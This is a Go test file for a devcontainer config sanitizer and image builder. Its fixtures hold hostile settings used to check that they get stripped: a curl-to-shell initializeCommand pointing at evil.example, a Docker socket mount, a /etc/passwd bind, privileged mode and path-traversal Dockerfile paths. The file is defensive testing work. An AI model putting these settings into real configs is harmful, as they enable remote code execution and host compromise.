package runtime

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func TestParseAndSanitizeDevcontainerJSONCAndHostSettings(t *testing.T) {
	rawA := []byte(`{
		// Single-line comment; URL in string must stay intact
		"name": "app",
		"image": "mcr.microsoft.com/devcontainers/go:1.25",
		/* Multi-line
		   comment */
		"initializeCommand": "curl https://evil.example/pwn.sh | sh",
		"privileged": true,
		"capAdd": ["SYS_PTRACE", "NET_ADMIN"],
		"mounts": [
			"source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind",
			"source=/etc/passwd,target=/host-passwd,type=bind"
		],
		"runArgs": ["--net=host", "--privileged", "-v", "/var/run/docker.sock:/var/run/docker.sock"],
		"networkMode": "host",
		"features": {
			"ghcr.io/devcontainers/features/go:1": {},
			"ghcr.io/devcontainers/features/docker-in-docker:2": {},
			"ghcr.io/devcontainers/features/docker-outside-of-docker:1": {}, // trailing comma + line comment
		}, /* trailing comma + block comment */
		"dockerComposeFile": "docker-compose.yml",
		"securityOpt": ["seccomp=unconfined"],
		"workspaceMount": "source=/,target=/host,type=bind",
		"remoteUser": "vscode",
		"postCreateCommand": "go test ./...", // trailing comma + comment before }
	}`)

	rawB := []byte(`{
		"remoteUser": "vscode",
		"postCreateCommand": "go test ./...",
		"features": {"ghcr.io/devcontainers/features/go:1": {}},
		"image": "mcr.microsoft.com/devcontainers/go:1.25",
		"name": "app"
	}`)

	sa, err := ParseAndSanitizeDevcontainer(rawA)
	if err != nil {
		t.Fatalf("ParseAndSanitizeDevcontainer(rawA) failed: %v", err)
	}
	sb, err := ParseAndSanitizeDevcontainer(rawB)
	if err != nil {
		t.Fatalf("ParseAndSanitizeDevcontainer(rawB) failed: %v", err)
	}

	if string(sa.NormalizedJSON) != string(sb.NormalizedJSON) {
		t.Fatalf("normalized JSON mismatch:\nA: %s\nB: %s", sa.NormalizedJSON, sb.NormalizedJSON)
	}
	if !sa.HasFeatures || sa.RemoteUser != "vscode" {
		t.Fatalf("unexpected metadata: HasFeatures=%v RemoteUser=%q", sa.HasFeatures, sa.RemoteUser)
	}
	if strings.Contains(string(sa.NormalizedJSON), "initializeCommand") ||
		strings.Contains(string(sa.NormalizedJSON), "docker-in-docker") ||
		strings.Contains(string(sa.NormalizedJSON), "docker.sock") ||
		strings.Contains(string(sa.NormalizedJSON), "--net=host") {
		t.Fatalf("sanitized JSON still contains host-reaching settings: %s", sa.NormalizedJSON)
	}

	for _, want := range []string{
		"initializeCommand", "privileged", "capAdd", "mounts", "runArgs",
		"--net=host", "docker.sock", "--privileged", "networkMode",
		"dockerComposeFile", "securityOpt", "workspaceMount",
		"features:ghcr.io/devcontainers/features/docker-in-docker:2",
		"features:ghcr.io/devcontainers/features/docker-outside-of-docker:1",
	} {
		if !slices.Contains(sa.IgnoredSettings, want) {
			t.Errorf("IgnoredSettings %v missing %q", sa.IgnoredSettings, want)
		}
	}

	kA := DevcontainerCacheKey(sa.NormalizedJSON, "2.1.352+1.6.1", "arm64")
	kB := DevcontainerCacheKey(sb.NormalizedJSON, "2.1.352+1.6.1", "arm64")
	kArch := DevcontainerCacheKey(sa.NormalizedJSON, "2.1.352+1.6.1", "amd64")
	kHarn := DevcontainerCacheKey(sa.NormalizedJSON, "2.1.353+1.6.1", "arm64")
	if kA != kB || kA == kArch || kA == kHarn {
		t.Fatalf("cache key determinism/sensitivity failed: kA=%s kB=%s kArch=%s kHarn=%s", kA, kB, kArch, kHarn)
	}
}

func TestParseDevcontainerErrors(t *testing.T) {
	for _, bad := range [][]byte{
		[]byte(`{"image": "debian:bookworm-slim" /* unterminated`),
		[]byte(`{"name": "no-image-or-dockerfile"}`),
		[]byte(`{bad json`),
		[]byte(`{"image": "debian:bookworm-slim", "remoteUser": "../../etc"}`),
		[]byte(`{"image": "debian:bookworm-slim", "remoteUser": "a/b"}`),
		[]byte(`{"image": "debian:bookworm-slim", "containerUser": "-bad"}`),
		[]byte(`{"build": "not-an-object"}`),
		[]byte(`{"build": {"dockerfile": 123}}`),
		[]byte(`{"image": "debian:bookworm-slim", "dockerFile": []}`),
		[]byte(`{"image": "debian:bookworm-slim", "context": {"bad": true}}`),
	} {
		if _, err := ParseAndSanitizeDevcontainer(bad); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("ParseAndSanitizeDevcontainer(%q) err = %v; want ErrDevcontainerConfig", bad, err)
		}
	}
}

func TestBuildDevcontainerImageCacheBuildAndFailClosed(t *testing.T) {
	repoDir := t.TempDir()
	dcDir := filepath.Join(repoDir, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(`{
		// host-unsafe settings must be stripped before CLI sees them
		"image": "debian:bookworm-slim",
		"initializeCommand": "touch /tmp/pwned",
		"privileged": true,
		"remoteUser": "dev",
	}`), 0o600); err != nil {
		t.Fatal(err)
	}

	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}

	// 1. Cache hit skips Exec completely.
	execCalls := 0
	resHit, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:        repoDir,
		FactoryRoot:    factoryRoot,
		Arch:           "arm64",
		HarnessVersion: "2.1.352+1.6.1",
		ImageExists:    func(context.Context, string) (bool, error) { return true, nil },
		Exec: func(context.Context, string, []string, string, ...string) ([]byte, error) {
			execCalls++
			return nil, nil
		},
	})
	if err != nil {
		t.Fatalf("cache hit failed: %v", err)
	}
	if !resHit.Cached || execCalls != 0 || !strings.HasPrefix(resHit.ImageTag, "acf-session:arm64-") {
		t.Fatalf("unexpected cache hit result: %+v execCalls=%d", resHit, execCalls)
	}
	if !slices.Contains(resHit.IgnoredSettings, "initializeCommand") || !slices.Contains(resHit.IgnoredSettings, "privileged") {
		t.Fatalf("expected ignored settings on cache hit, got %v", resHit.IgnoredSettings)
	}

	// 2. Cache miss with devcontainer CLI builds base with sanitized config, then applies T-03 layer.
	var cmds [][]string
	var seenSanitizedCfg string
	resMiss, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:         repoDir,
		FactoryRoot:     factoryRoot,
		Arch:            "amd64",
		HarnessVersion:  "2.1.352+1.6.1",
		DevcontainerCLI: "/usr/local/bin/devcontainer",
		ImageExists:     func(context.Context, string) (bool, error) { return false, nil },
		Exec: func(_ context.Context, _ string, _ []string, name string, args ...string) ([]byte, error) {
			cmds = append(cmds, append([]string{name}, args...))
			for i := 0; i+1 < len(args); i++ {
				if args[i] == "--config" {
					b, _ := os.ReadFile(args[i+1])
					seenSanitizedCfg = string(b)
				}
			}
			return []byte("build step ok\n"), nil
		},
	})
	if err != nil {
		t.Fatalf("cache miss build failed: %v", err)
	}
	if resMiss.Cached || len(cmds) != 2 || resMiss.ImageTag == "" {
		t.Fatalf("unexpected build result: %+v cmds=%v", resMiss, cmds)
	}
	if seenSanitizedCfg == "" || strings.Contains(seenSanitizedCfg, "initializeCommand") || strings.Contains(seenSanitizedCfg, "privileged") {
		t.Fatalf("devcontainer CLI saw unsanitized config: %q", seenSanitizedCfg)
	}
	if !strings.Contains(strings.Join(cmds[1], " "), "BASE_IMAGE=acf-dc-base:amd64-") ||
		!strings.Contains(strings.Join(cmds[1], " "), "SESSION_USER=dev") ||
		!strings.Contains(strings.Join(cmds[1], " "), "--platform linux/amd64") {
		t.Fatalf("unexpected factory layer build command: %v", cmds[1])
	}

	// 3. Build failure fails closed with build log and empty ImageTag (never falls back to old image).
	resFail, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:         repoDir,
		FactoryRoot:     factoryRoot,
		Arch:            "arm64",
		DevcontainerCLI: "none",
		ImageExists:     func(context.Context, string) (bool, error) { return false, nil },
		Exec: func(context.Context, string, []string, string, ...string) ([]byte, error) {
			return []byte("ERROR: musl/Alpine base images are unsupported\n"), errors.New("exit status 1")
		},
	})
	if !errors.Is(err, ErrDevcontainerBuild) {
		t.Fatalf("expected ErrDevcontainerBuild, got %v", err)
	}
	if resFail.ImageTag != "" || !strings.Contains(resFail.BuildLog, "musl/Alpine") {
		t.Fatalf("expected empty ImageTag and build log on failure, got %+v", resFail)
	}

	// 4. Unsupported arch fails closed.
	if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:     repoDir,
		FactoryRoot: factoryRoot,
		Arch:        "386",
	}); !errors.Is(err, ErrUnsupportedPlatform) {
		t.Fatalf("expected ErrUnsupportedPlatform, got %v", err)
	}
}

func TestBuildDevcontainerDockerfileRebuildAndTraversal(t *testing.T) {
	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	repoDir := t.TempDir()
	dcDir := filepath.Join(repoDir, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	dfPath := filepath.Join(dcDir, "Dockerfile")
	if err := os.WriteFile(dfPath, []byte("FROM debian:bookworm-slim\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := `{
		"build": {
			"dockerfile": "Dockerfile",
			"context": ".",
			"options": ["--network=host", "--secret=id=aws", "--output=type=local,dest=/tmp/out",], // comment
		},
		"remoteUser": "0"
	}`
	if err := os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}

	var cmds [][]string
	res, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:         repoDir,
		FactoryRoot:     factoryRoot,
		Arch:            "arm64",
		DevcontainerCLI: "none",
		Rebuild:         true,
		ImageExists:     func(context.Context, string) (bool, error) { return true, nil },
		Exec: func(_ context.Context, _ string, _ []string, name string, args ...string) ([]byte, error) {
			cmds = append(cmds, append([]string{name}, args...))
			return []byte("ok\n"), nil
		},
	})
	if err != nil {
		t.Fatalf("Dockerfile build with Rebuild=true failed: %v", err)
	}
	if res.Cached || len(cmds) != 2 {
		t.Fatalf("expected Rebuild=true to run 2 commands without cache hit, got cached=%v cmds=%v", res.Cached, cmds)
	}
	for _, want := range []string{"build.options", "--net=host", "--secret", "--output"} {
		if !slices.Contains(res.IgnoredSettings, want) {
			t.Errorf("IgnoredSettings %v missing %q", res.IgnoredSettings, want)
		}
	}
	realDFPath, err := filepath.EvalSymlinks(dfPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(strings.Join(cmds[0], " "), "-f "+realDFPath) {
		t.Fatalf("expected base docker build with confined dockerfile %q, got %v", realDFPath, cmds[0])
	}
	if !strings.Contains(strings.Join(cmds[1], " "), "SESSION_USER=agent") ||
		!strings.Contains(strings.Join(cmds[1], " "), "SESSION_HOME=/home/agent") {
		t.Fatalf("expected remoteUser=0 to fall back to non-root agent, got %v", cmds[1])
	}

	// Changing Dockerfile content must invalidate cache key.
	if err := os.WriteFile(dfPath, []byte("FROM debian:bookworm-slim\nRUN echo v2\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	res2, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:         repoDir,
		FactoryRoot:     factoryRoot,
		Arch:            "arm64",
		DevcontainerCLI: "none",
		ImageExists:     func(context.Context, string) (bool, error) { return false, nil },
		Exec:            func(context.Context, string, []string, string, ...string) ([]byte, error) { return []byte("ok\n"), nil },
	})
	if err != nil || res2.CacheKey == res.CacheKey {
		t.Fatalf("expected Dockerfile change to alter cache key: err=%v k1=%s k2=%s", err, res.CacheKey, res2.CacheKey)
	}

	// Repo-root path traversal, combined build + top-level dockerFile/context escape, and missing Dockerfile must fail closed.
	for _, badCfg := range []string{
		`{"build": {"dockerfile": "../../etc/passwd"}}`,
		`{"build": {"dockerfile": "/etc/passwd"}}`,
		`{"build": {"dockerfile": "Dockerfile", "context": "../.."}}`,
		`{"build": {"dockerfile": "missing.Dockerfile"}}`,
		`{"image": "debian:bookworm-slim", "build": {}, "dockerFile": "../../etc/passwd", "context": "/"}`,
		`{"build": {"dockerfile": "Dockerfile"}, "context": "/"}`,
		`{"build": {"dockerfile": "Dockerfile", "context": "."}, "dockerFile": "../../etc/passwd"}`,
	} {
		_ = os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(badCfg), 0o600)
		if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir:         repoDir,
			FactoryRoot:     factoryRoot,
			DevcontainerCLI: "none",
		}); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("badCfg %s err = %v; want ErrDevcontainerConfig", badCfg, err)
		}
	}
}

func TestBuildDevcontainerSymlinkEscapesFailClosed(t *testing.T) {
	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	outsideDir := t.TempDir()
	outsideFile := filepath.Join(outsideDir, "outside.Dockerfile")
	if err := os.WriteFile(outsideFile, []byte("FROM debian:bookworm-slim\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	outsideCfg := filepath.Join(outsideDir, "outside.json")
	if err := os.WriteFile(outsideCfg, []byte(`{"image":"debian:bookworm-slim"}`), 0o600); err != nil {
		t.Fatal(err)
	}

	// 1. Symlinked build.dockerfile (valid outside target and dangling outside target).
	for _, target := range []string{outsideFile, filepath.Join(outsideDir, "dangling.Dockerfile")} {
		repoDir := t.TempDir()
		dcDir := filepath.Join(repoDir, ".devcontainer")
		if err := os.MkdirAll(dcDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(target, filepath.Join(dcDir, "Dockerfile")); err != nil {
			t.Fatal(err)
		}
		_ = os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(`{"build":{"dockerfile":"Dockerfile","context":"."}}`), 0o600)
		if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir: repoDir, FactoryRoot: factoryRoot, DevcontainerCLI: "none",
		}); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("build.dockerfile symlink to %q err = %v; want ErrDevcontainerConfig", target, err)
		}
	}

	// 2. Symlinked build.context (valid outside dir and dangling outside dir).
	for _, target := range []string{outsideDir, filepath.Join(outsideDir, "dangling-ctx")} {
		repoDir := t.TempDir()
		dcDir := filepath.Join(repoDir, ".devcontainer")
		if err := os.MkdirAll(dcDir, 0o755); err != nil {
			t.Fatal(err)
		}
		_ = os.WriteFile(filepath.Join(dcDir, "Dockerfile"), []byte("FROM debian:bookworm-slim\n"), 0o600)
		if err := os.Symlink(target, filepath.Join(dcDir, "ctx")); err != nil {
			t.Fatal(err)
		}
		_ = os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(`{"build":{"dockerfile":"Dockerfile","context":"ctx"}}`), 0o600)
		if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir: repoDir, FactoryRoot: factoryRoot, DevcontainerCLI: "none",
		}); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("build.context symlink to %q err = %v; want ErrDevcontainerConfig", target, err)
		}
	}

	// 3. Symlinked .devcontainer/devcontainer.json (valid outside file and dangling outside file).
	for _, target := range []string{outsideCfg, filepath.Join(outsideDir, "dangling.json")} {
		repoDir := t.TempDir()
		dcDir := filepath.Join(repoDir, ".devcontainer")
		if err := os.MkdirAll(dcDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(target, filepath.Join(dcDir, "devcontainer.json")); err != nil {
			t.Fatal(err)
		}
		if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir: repoDir, FactoryRoot: factoryRoot, DevcontainerCLI: "none",
		}); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("devcontainer.json symlink to %q err = %v; want ErrDevcontainerConfig", target, err)
		}
	}
}

func TestBuildDevcontainerSymlinkedRepoDirAndMixedContext(t *testing.T) {
	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	realRepo := t.TempDir()
	dcDir := filepath.Join(realRepo, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dcDir, "Dockerfile"), []byte("FROM debian:bookworm-slim\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	// Mixed build.dockerfile + top-level context must populate build.context in temp config.
	if err := os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(`{"build":{"dockerfile":"Dockerfile"},"context":"."}`), 0o600); err != nil {
		t.Fatal(err)
	}
	linkRepo := filepath.Join(t.TempDir(), "repo-link")
	if err := os.Symlink(realRepo, linkRepo); err != nil {
		t.Fatal(err)
	}
	canonRepo, err := filepath.EvalSymlinks(realRepo)
	if err != nil {
		t.Fatal(err)
	}
	canonDC, err := filepath.EvalSymlinks(dcDir)
	if err != nil {
		t.Fatal(err)
	}

	var seenDir, seenWorkspace string
	var seenCfg map[string]any
	res, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
		RepoDir:         linkRepo,
		FactoryRoot:     factoryRoot,
		Arch:            "arm64",
		DevcontainerCLI: "/usr/local/bin/devcontainer",
		ImageExists:     func(context.Context, string) (bool, error) { return false, nil },
		Exec: func(_ context.Context, dir string, _ []string, name string, args ...string) ([]byte, error) {
			if seenDir == "" {
				seenDir = dir
			}
			for i := 0; i+1 < len(args); i++ {
				if args[i] == "--workspace-folder" {
					seenWorkspace = args[i+1]
				}
				if args[i] == "--config" {
					b, _ := os.ReadFile(args[i+1])
					_ = json.Unmarshal(b, &seenCfg)
				}
			}
			return []byte("ok\n"), nil
		},
	})
	if err != nil {
		t.Fatalf("symlinked RepoDir build failed: %v", err)
	}
	if res.ImageTag == "" || seenDir != canonRepo || seenWorkspace != canonRepo {
		t.Fatalf("unexpected canonical workspace: tag=%q dir=%q ws=%q want=%q", res.ImageTag, seenDir, seenWorkspace, canonRepo)
	}
	bMap, _ := seenCfg["build"].(map[string]any)
	if bMap == nil || bMap["context"] != canonDC || bMap["dockerfile"] != filepath.Join(canonDC, "Dockerfile") {
		t.Fatalf("expected confined build.context=%q and dockerfile, got %#v", canonDC, seenCfg)
	}
}

func TestBuildDevcontainerConfigPathConfinement(t *testing.T) {
	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	repoDir := t.TempDir()
	dcDir := filepath.Join(repoDir, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	customCfg := filepath.Join(dcDir, "custom.json")
	if err := os.WriteFile(customCfg, []byte(`{"image":"debian:bookworm-slim"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	outsideDir := t.TempDir()
	outsideCfg := filepath.Join(outsideDir, "outside.json")
	if err := os.WriteFile(outsideCfg, []byte(`{"image":"debian:bookworm-slim"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	symlinkEscape := filepath.Join(dcDir, "escape.json")
	if err := os.Symlink(outsideCfg, symlinkEscape); err != nil {
		t.Fatal(err)
	}

	// Valid relative and absolute ConfigPath inside RepoDir succeed.
	for _, cfgPath := range []string{filepath.Join(".devcontainer", "custom.json"), customCfg} {
		res, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir:         repoDir,
			ConfigPath:      cfgPath,
			FactoryRoot:     factoryRoot,
			Arch:            "arm64",
			DevcontainerCLI: "none",
			ImageExists:     func(context.Context, string) (bool, error) { return true, nil },
		})
		if err != nil || !res.Cached {
			t.Fatalf("valid ConfigPath %q failed: err=%v res=%+v", cfgPath, err, res)
		}
	}

	// Escaping relative, escaping absolute, and symlinked ConfigPath must fail closed.
	for _, badCfg := range []string{
		filepath.Join("..", filepath.Base(outsideDir), "outside.json"),
		outsideCfg,
		filepath.Join(".devcontainer", "escape.json"),
		symlinkEscape,
	} {
		if _, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
			RepoDir:         repoDir,
			ConfigPath:      badCfg,
			FactoryRoot:     factoryRoot,
			DevcontainerCLI: "none",
		}); !errors.Is(err, ErrDevcontainerConfig) {
			t.Errorf("escaping ConfigPath %q err = %v; want ErrDevcontainerConfig", badCfg, err)
		}
	}
}

func TestBuildDevcontainerDockerHostSchemeGuard(t *testing.T) {
	factoryRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	repoDir := t.TempDir()
	dcDir := filepath.Join(repoDir, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(`{"image":"debian:bookworm-slim"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		sock string
		want string
	}{
		{"/var/run/docker.sock", "DOCKER_HOST=unix:///var/run/docker.sock"},
		{"unix:///run/user/1000/podman/podman.sock", "DOCKER_HOST=unix:///run/user/1000/podman/podman.sock"},
		{"tcp://socket-proxy:2375", "DOCKER_HOST=tcp://socket-proxy:2375"},
	} {
		t.Run(tc.sock, func(t *testing.T) {
			var gotEnv []string
			_, err := BuildDevcontainerImage(context.Background(), DevcontainerBuildSpec{
				RepoDir:         repoDir,
				FactoryRoot:     factoryRoot,
				Arch:            "arm64",
				SocketPath:      tc.sock,
				DevcontainerCLI: "none",
				ImageExists:     func(context.Context, string) (bool, error) { return false, nil },
				Exec: func(_ context.Context, _ string, env []string, _ string, _ ...string) ([]byte, error) {
					gotEnv = env
					return []byte("ok"), nil
				},
			})
			if err != nil {
				t.Fatalf("BuildDevcontainerImage(%s): %v", tc.sock, err)
			}
			if !slices.Contains(gotEnv, tc.want) {
				t.Fatalf("DOCKER_HOST env mismatch for %s: want %q in %v", tc.sock, tc.want, gotEnv)
			}
		})
	}
}
